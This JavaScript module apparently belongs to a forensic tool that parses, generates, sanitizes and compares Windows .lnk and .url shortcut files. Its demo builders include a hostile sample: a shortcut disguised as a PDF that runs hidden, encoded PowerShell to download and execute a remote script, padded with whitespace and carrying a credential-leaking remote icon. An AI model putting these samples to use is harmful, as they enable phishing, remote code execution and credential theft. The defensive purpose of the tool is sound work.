    tracker: { valid: false, machineId: '', macAddress: '', createdUtc: '', clockSequence: -1 },
    legacyCandidates: [],
    hasLegacyNonAscii: false,
    audit: auditUrl(urlObj, fileName),
    sections,
  };
}

export function generateUrl(shortcut) {
  const lines = ['[InternetShortcut]'];
  if (!shortcut.url || !shortcut.url.trim()) throw new Error('URL is required.');
  lines.push(`URL=${shortcut.url.trim()}`);
  if (shortcut.workingDir) lines.push(`WorkingDirectory=${shortcut.workingDir}`);
  if (shortcut.iconFile) {
    lines.push(`IconFile=${shortcut.iconFile}`);
    lines.push(`IconIndex=${shortcut.iconIndex || 0}`);
  }
  if (shortcut.hotKey) lines.push(`HotKey=${shortcut.hotKey}`);
  return new TextEncoder().encode(lines.join('\r\n') + '\r\n');
}

export function parseShortcut(inputBytes, options = {}) {
  const bytes = toUint8Array(inputBytes);
  if (isUrlBytes(bytes, options.fileName)) {
    return parseUrl(bytes, options);
  }
  return parseLnk(bytes, options);
}

// --- Unicode .lnk Binary Writer ---
class ByteWriter {
  constructor() {
    this.chunks = [];
    this.length = 0;
  }

  pushBytes(arr) {
    const u8 = arr instanceof Uint8Array ? arr : new Uint8Array(arr);
    this.chunks.push(u8);
    this.length += u8.length;
  }

  pushZeros(n) {
    if (n > 0) this.pushBytes(new Uint8Array(n));
  }

  u8(v) {
    this.pushBytes([v & 0xff]);
  }

  u16(v) {
    this.pushBytes([v & 0xff, (v >>> 8) & 0xff]);
  }

  u32(v) {
    this.pushBytes([v & 0xff, (v >>> 8) & 0xff, (v >>> 16) & 0xff, (v >>> 24) & 0xff]);
  }

  i32(v) {
    this.u32(v | 0);
  }

  latin1(str) {
    const out = new Uint8Array(str.length);
    for (let i = 0; i < str.length; i++) {
      const c = str.charCodeAt(i);
      out[i] = c <= 0xff ? c : 0x3f;
    }
    this.pushBytes(out);
  }

  utf16le(str) {
    const out = new Uint8Array(str.length * 2);
    for (let i = 0; i < str.length; i++) {
      const c = str.charCodeAt(i);
      out[i * 2] = c & 0xff;
      out[i * 2 + 1] = (c >>> 8) & 0xff;
    }
    this.pushBytes(out);
  }

  toUint8Array() {
    const out = new Uint8Array(this.length);
    let pos = 0;
    for (const c of this.chunks) {
      out.set(c, pos);
      pos += c.length;
    }
    return out;
  }
}

function patchU32(arr, offset, val) {
  arr[offset] = val & 0xff;
  arr[offset + 1] = (val >>> 8) & 0xff;
  arr[offset + 2] = (val >>> 16) & 0xff;
  arr[offset + 3] = (val >>> 24) & 0xff;
}

function buildLocalItems(target, directory) {
  const w = new ByteWriter();
  w.pushBytes([
    0x14, 0x00, 0x1f, 0x50, 0xe0, 0x4f, 0xd0, 0x20, 0xea, 0x3a,
    0x69, 0x10, 0xa2, 0xd8, 0x08, 0x00, 0x2b, 0x30, 0x30, 0x9d,
  ]);
  w.u16(25);
  w.u8(0x2f);
  w.latin1(target.slice(0, 3));
  w.pushZeros(19);

  const parts = target.slice(3).split('\\').filter(Boolean);
  for (let i = 0; i < parts.length; i++) {
    const name = parts[i];
    if (name === '.' || name === '..') return new Uint8Array(0);
    const folder = directory || i + 1 < parts.length;
    const itemSize = 14 + 2 * (name.length + 2);
    if (w.length + itemSize + 2 > 65535) return new Uint8Array(0);
    w.u16(itemSize);
    w.u8(folder ? 0x35 : 0x36);
    w.u8(0);
    w.u32(0);
    w.u32(0);
    w.u16(folder ? 0x10 : 0x80);
    w.utf16le(name);
    w.u32(0);
  }
  w.u16(0);
  return w.toUint8Array();
}

function buildLinkInfo(target, network) {
  const w = new ByteWriter();
  w.pushZeros(36);
  const patches = [];
  let suffix = '';

  if (network) {
    const parts = target.slice(2).split('\\');
    if (parts.length < 2 || !parts[0] || !parts[1]) {
      throw new Error('Enter a server and share name.');
    }
    const shareW = new ByteWriter();
    shareW.pushZeros(28);
    const ansiOff = shareW.length;
    shareW.latin1(`\\\\${parts[0]}\\${parts[1]}`);
    shareW.u8(0);
    const wideOff = shareW.length;
    shareW.utf16le(`\\\\${parts[0]}\\${parts[1]}`);
    shareW.u16(0);
    const shareBuf = shareW.toUint8Array();
    patchU32(shareBuf, 0, shareBuf.length);
    patchU32(shareBuf, 8, ansiOff);
    patchU32(shareBuf, 20, wideOff);

    patches.push([20, w.length]);
    w.pushBytes(shareBuf);
    suffix = parts.slice(2).join('\\');
  } else {
    patches.push([12, w.length]);
    for (const n of [17, 0, 0, 16]) w.u32(n);
    w.u8(0);
    patches.push([16, w.length]);
    w.latin1(target);
    w.u8(0);
    patches.push([28, w.length]);
    w.utf16le(target);
    w.u16(0);
  }

  patches.push([24, w.length]);
  w.latin1(suffix);
  w.u8(0);
  patches.push([32, w.length]);
  w.utf16le(suffix);
  w.u16(0);

  const buf = w.toUint8Array();
  patchU32(buf, 0, buf.length);
  patchU32(buf, 4, 36);
  patchU32(buf, 8, network ? 2 : 1);
  for (const [off, val] of patches) patchU32(buf, off, val);
  return buf;
}

function buildEnvExtraBlock(signatureId, value) {
  const w = new ByteWriter();
  w.u32(788);
  w.u32(signatureId);
  const ansiStr = value.slice(0, 259);
  w.latin1(ansiStr);
  w.pushZeros(260 - ansiStr.length);
  const wideStr = value.slice(0, 259);
  w.utf16le(wideStr);
  w.pushZeros((260 - wideStr.length) * 2);
  return w.toUint8Array();
}

export function generateLnk(input) {
  if (wasmModule && input && input._useWasm !== false) {
    try {
      const payload = JSON.stringify({
        target: input.target || '',
        description: input.description || '',
        workingDir: input.workingDir || '',
        arguments: input.arguments || '',
        icon: input.icon || '',
        iconIndex: Number(input.iconIndex || 0),
        show: Number(input.show || 1),
        hotKey: Number(input.hotKey || 0),
        directory: Boolean(input.directory),
        runAsAdmin: Boolean(input.runAsAdmin),
      });
      return wasmModule.generateLnkBytes(payload);
    } catch {
      // Fallback to JS generator
    }
  }

  const target = String(input.target || '').replaceAll('/', '\\');
  const workingDir = String(input.workingDir || '').replaceAll('/', '\\');
  const icon = String(input.icon || '').replaceAll('/', '\\');
  const description = String(input.description || '');
  const args = String(input.arguments || '');
  const iconIndex = Number(input.iconIndex || 0) | 0;
  const show = Number(input.show || 1) >>> 0;
  const hotKey = Number(input.hotKey || 0) & 0xffff;
  const directory = Boolean(input.directory);
  const runAsAdmin = Boolean(input.runAsAdmin);

  const network = target.startsWith('\\\\');
  const drive = /^[A-Za-z]:\\/.test(target);
  const envTarget = !network && !drive && hasEnvVar(target);
  const envIcon = hasEnvVar(icon);

  if (
    !target.trim() ||
    target.length > 32767 ||
    target.includes('\0') ||
    target.includes('"') ||
    (!network && target.startsWith('\\')) ||
    target.slice(drive ? 2 : 0).includes(':')
  ) {
    throw new Error('Enter an unquoted Windows drive, UNC, %ENV%, or relative path.');
  }
  if (show !== 1 && show !== 3 && show !== 7) {
    throw new Error('Invalid window mode.');
  }

  const absolute = network || drive;
  const items = drive ? buildLocalItems(target, directory) : new Uint8Array(0);
  let flags = 0x80 | (absolute ? 2 : 0) | (items.length ? 1 : 0);
  if (runAsAdmin) flags |= 0x00002000;
  if (envTarget) flags |= 0x00000200 | 0x02000000;
  if (envIcon) flags |= 0x00004000;

  const strings = new ByteWriter();
  const relField = absolute || envTarget ? '' : target;
  const fields = [description, relField, workingDir, args, icon];
  let bit = 4;
  for (const field of fields) {
    if (field.length > 0) {
      if (field.length > 65535 || field.includes('\0')) {
        throw new Error('Invalid or excessively long text field.');
      }
      flags |= bit;
      strings.u16(field.length);
      strings.utf16le(field);
    }
    bit <<= 1;
  }

  const out = new ByteWriter();
  out.pushBytes(LNK_SIGNATURE);
  out.u32(flags);
  out.u32(directory ? 0x10 : 0x80);
  out.pushZeros(28); // Created, Accessed, Modified (24) + FileSize (4)
  out.i32(iconIndex);
  out.u32(show);
  out.u16(hotKey);
  out.pushZeros(10); // Reserved1..3

  if (items.length > 0) {
    out.u16(items.length);
    out.pushBytes(items);
  }
  if (absolute) {
    out.pushBytes(buildLinkInfo(target, network));
  }
  out.pushBytes(strings.toUint8Array());
  if (envTarget) out.pushBytes(buildEnvExtraBlock(0xa0000001, target));
  if (envIcon) out.pushBytes(buildEnvExtraBlock(0xa0000007, icon));
  out.u32(0); // Terminal block
  return out.toUint8Array();
}

// --- Sanitizer ---
export function sanitizeLnk(report) {
  const actions = [];
  const clean = { ...report.link };

  if (report.tracker?.valid) actions.push('Removed TrackerDataBlock (Machine ID, MAC & UUIDv1 metadata)');
  if (report.trailingSize > 0) actions.push(`Stripped ${report.trailingSize}-byte trailing overlay (${report.overlayMagic})`);

  // Normalize excessive CVE-2025-9491 padding whitespace in arguments
  if (clean.arguments && /[\r\n\t]|[ ]{8,}/.test(clean.arguments)) {
    clean.arguments = clean.arguments.replace(/[\r\n\t]+/g, ' ').replace(/[ ]{2,}/g, ' ').trim();
    actions.push('Collapsed suspicious argument whitespace/control-char padding');
  }

  // Strip remote UNC/HTTP icon to block NTLM credential leaks
  if (clean.icon && /^(\\\\|https?:\/\/)/i.test(clean.icon)) {
    clean.icon = '';
    clean.iconIndex = 0;
    actions.push('Cleared remote UNC/HTTP icon path (preventing NTLM leak)');
  }

  const bytes = generateLnk(clean);
  if (actions.length === 0) {
    actions.push('Rebuilt clean minimal Unicode .lnk without extra tracking blocks');
  }
  return { bytes, actions, shortcut: clean };
}

// --- Diff Engine ---
export function diffReports(reportA, reportB) {
  const rows = [];
  const addRow = (group, field, valA, valB) => {
    const a = valA === undefined || valA === null ? '' : String(valA);
    const b = valB === undefined || valB === null ? '' : String(valB);
    let status = 'same';
    if (a !== b) {
      if (!a && b) status = 'added';
      else if (a && !b) status = 'removed';
      else status = 'changed';
    }
    rows.push({ group, field, a, b, status });
  };

  addRow('Summary', 'Format', reportA.format.toUpperCase(), reportB.format.toUpperCase());
  addRow('Summary', 'Target', reportA.link.target, reportB.link.target);
  addRow('Summary', 'Effective Command', reportA.effectiveCommand, reportB.effectiveCommand);
  addRow('Summary', 'Working Directory', reportA.link.workingDir, reportB.link.workingDir);
  addRow('Summary', 'Arguments', reportA.link.arguments, reportB.link.arguments);
  addRow('Summary', 'Description', reportA.link.description, reportB.link.description);
  addRow('Summary', 'Icon Location', reportA.link.icon, reportB.link.icon);
  addRow('Summary', 'Icon Index', reportA.link.iconIndex, reportB.link.iconIndex);
  addRow('Summary', 'Window Mode', reportA.link.show === 3 ? 'Maximized' : reportA.link.show === 7 ? 'Minimized' : 'Normal', reportB.link.show === 3 ? 'Maximized' : reportB.link.show === 7 ? 'Minimized' : 'Normal');
  addRow('Summary', 'Hotkey', reportA.link.hotKeyText, reportB.link.hotKeyText);
  addRow('Summary', 'Directory Flag', reportA.link.directory ? 'Yes' : 'No', reportB.link.directory ? 'Yes' : 'No');
  addRow('Summary', 'Run as Admin (UAC)', reportA.link.runAsAdmin ? 'Yes' : 'No', reportB.link.runAsAdmin ? 'Yes' : 'No');

  addRow('Metadata', 'File Size', `${reportA.fileSize} bytes`, `${reportB.fileSize} bytes`);
  addRow('Metadata', 'SHA-256', reportA.fileSha256, reportB.fileSha256);
  addRow('Metadata', 'LinkFlags', hex32(reportA.flags), hex32(reportB.flags));
  addRow('Metadata', 'Created (UTC)', reportA.createdUtc, reportB.createdUtc);
  addRow('Metadata', 'Modified (UTC)', reportA.modifiedUtc, reportB.modifiedUtc);
  addRow('Metadata', 'Accessed (UTC)', reportA.accessedUtc, reportB.accessedUtc);

  addRow('Forensics', 'Tracker Machine ID', reportA.tracker?.machineId || '', reportB.tracker?.machineId || '');
  addRow('Forensics', 'Tracker MAC (UUIDv1)', reportA.tracker?.macAddress || '', reportB.tracker?.macAddress || '');
  addRow('Forensics', 'Tracker Created (UTC)', reportA.tracker?.createdUtc || '', reportB.tracker?.createdUtc || '');
  addRow('Forensics', 'Trailing Overlay', reportA.trailingSize ? `${reportA.trailingSize} B (${reportA.overlayMagic})` : 'None', reportB.trailingSize ? `${reportB.trailingSize} B (${reportB.overlayMagic})` : 'None');

  addRow('Security Audit', 'Risk Level', `${reportA.audit.levelName} (${reportA.audit.score}/100)`, `${reportB.audit.levelName} (${reportB.audit.score}/100)`);
  addRow(
    'Security Audit',
    'Triggered Rules',
    reportA.audit.findings.map((f) => f.ruleId).join(', ') || 'None',
    reportB.audit.findings.map((f) => f.ruleId).join(', ') || 'None'
  );

  const changedCount = rows.filter((r) => r.status !== 'same').length;
  return {
    rows,
    changedCount,
    totalCount: rows.length,
    scoreDelta: reportB.audit.score - reportA.audit.score,
  };
}

// --- Export Helpers ---
export function exportJson(report, fileName = 'shortcut.lnk') {
  return JSON.stringify({ fileName, ...report }, null, 2);
}

export function exportMarkdown(report, fileName = 'shortcut.lnk') {
  const lines = [];
  lines.push(`# LnkAssistant Forensic Report — \`${fileName}\``);
  lines.push('');
  lines.push(`- **Format**: \`${report.format.toUpperCase()}\``);
  lines.push(`- **File Size**: ${report.fileSize} bytes`);
  lines.push(`- **SHA-256**: \`${report.fileSha256}\``);
  lines.push(`- **Risk Assessment**: **${report.audit.levelName}** (Score: ${report.audit.score}/100)`);
  lines.push(`- **Target**: \`${report.link.target || 'Unresolved'}\``);
  if (report.effectiveCommand) {
    lines.push(`- **Effective Command**: \`${report.effectiveCommand}\``);
  }
  lines.push('');

  if (report.audit.findings.length > 0) {
    lines.push('## Security Findings');
    lines.push('');
    lines.push('| Severity | Rule | Finding | Detail |');
    lines.push('| --- | --- | --- | --- |');
    for (const f of report.audit.findings) {
      lines.push(`| **${f.severityName}** | \`${f.ruleId}\` | ${f.title} | ${f.detail} |`);
    }
    lines.push('');
  }

  for (const sec of report.sections) {
    lines.push(`## ${sec.title}`);
    lines.push('');
    lines.push('| Field | Value | Offset |');
    lines.push('| --- | --- | --- |');
    for (const f of sec.fields) {
      const off = f.span ? `0x${f.span.offset.toString(16)} (${f.span.length} B)` : '—';
      const safeVal = String(f.value).replaceAll('|', '\\|').replaceAll('\n', ' ');
      lines.push(`| ${f.name} | \`${safeVal}\` | ${off} |`);
    }
    lines.push('');
  }
  return lines.join('\n');
}

// --- Built-in Sample Builders (for Demo & Testing) ---
export function buildSampleTrackerBlock(machineId = 'FINANCE-PC04', mac = [0x00, 0x50, 0x56, 0xc0, 0x00, 0x08], unixMs = 1718454645123, clockSeq = 0x1234) {
  const w = new ByteWriter();
  w.u32(96);
  w.u32(0xa0000003);
  w.u32(88);
  w.u32(0);
  const mid = machineId.slice(0, 15);
  w.latin1(mid);
  w.pushZeros(16 - mid.length);

  const pushUuidV1 = () => {
    const ts100ns = (BigInt(unixMs) + 12219292800000n) * 10000n;
    const d1 = Number(ts100ns & 0xffffffffn) >>> 0;
    const d2 = Number((ts100ns >> 32n) & 0xffffn);
    const d3 = Number(((ts100ns >> 48n) & 0x0fffn) | 0x1000n);
    w.u32(d1);
    w.u16(d2);
    w.u16(d3);
    w.u8(0x80 | ((clockSeq >> 8) & 0x3f));
    w.u8(clockSeq & 0xff);
    w.pushBytes(mac);
  };

  // DroidVolume
  w.pushBytes([1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15, 16]);
  // DroidObject (UUIDv1)
  pushUuidV1();
  // BirthVolume
  w.pushBytes([1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15, 16]);
  // BirthObject (UUIDv1)
  pushUuidV1();
  return w.toUint8Array();
}

export function createDemoSample(kind) {
  if (kind === 'benign') {
    const bytes = generateLnk({
      target: 'C:\\Windows\\System32\\notepad.exe',
      workingDir: 'C:\\Notes',
      arguments: '"Weekly notes.txt"',
      description: 'Weekly notes',
      icon: 'C:\\Windows\\System32\\notepad.exe',
      iconIndex: 0,
      show: 1,
      hotKey: 0x064e,
    });
    return { fileName: 'Weekly notes.lnk', bytes };
  }
  if (kind === 'cve2025') {
    const base = generateLnk({
      target: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',
      workingDir: '%TEMP%',
      arguments:
        ' '.repeat(140) +
        '-w hidden -ep bypass -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAcwA6AC8ALwBlAHgAYQBtAHAAbABlAC4AaQBuAHYAYQBsAGkAZAAvAHAAYQB5AGwAbwBhAGQALgBwAHMAMQAnACkA',
      description: 'Q4 Financial Statement',
      icon: '\\\\198.51.100.42\\icons\\pdf.ico',
      iconIndex: 0,
      show: 7,
      runAsAdmin: false,
    });
    const tracker = buildSampleTrackerBlock('ACTOR-DEV01', [0x08, 0x00, 0x27, 0xab, 0xcd, 0xef]);
    const overlay = new TextEncoder().encode('MZ\x90\x00\x03\x00\x00\x00/* Demo PE overlay payload (inert) */');
    const out = new ByteWriter();
    out.pushBytes(base.subarray(0, base.length - 4));
    out.pushBytes(tracker);
    out.u32(0);
    out.pushBytes(overlay);
    return { fileName: 'Q4_Statement.pdf.lnk', bytes: out.toUint8Array() };
  }
  if (kind === 'forensic') {
    const base = generateLnk({
      target: '%SystemRoot%\\System32\\cmd.exe',
      workingDir: 'C:\\Tools',
      arguments: '/k echo Diagnostic Shell',
      description: 'Admin Diagnostic Shell',
      icon: '%SystemRoot%\\System32\\cmd.exe',
      iconIndex: 0,
      show: 1,
      runAsAdmin: true,
    });
    const tracker = buildSampleTrackerBlock('BUILD-NODE07', [0x00, 0x50, 0x56, 0xc0, 0x00, 0x08], 1718454645123, 0x1234);
    const out = new ByteWriter();
    out.pushBytes(base.subarray(0, base.length - 4));
    out.pushBytes(tracker);
    out.u32(0);
    return { fileName: 'DiagnosticShell.lnk', bytes: out.toUint8Array() };
  }
  if (kind === 'url') {
    const bytes = generateUrl({
      url: 'file://198.51.100.10/public/setup.exe',
      iconFile: '\\\\198.51.100.10\\public\\doc.ico',
      iconIndex: 0,
      workingDir: 'C:\\Users\\Public',
    });
    return { fileName: 'Invoice_Portal.pdf.url', bytes };
  }
  throw new Error(`Unknown sample kind: ${kind}`);
}
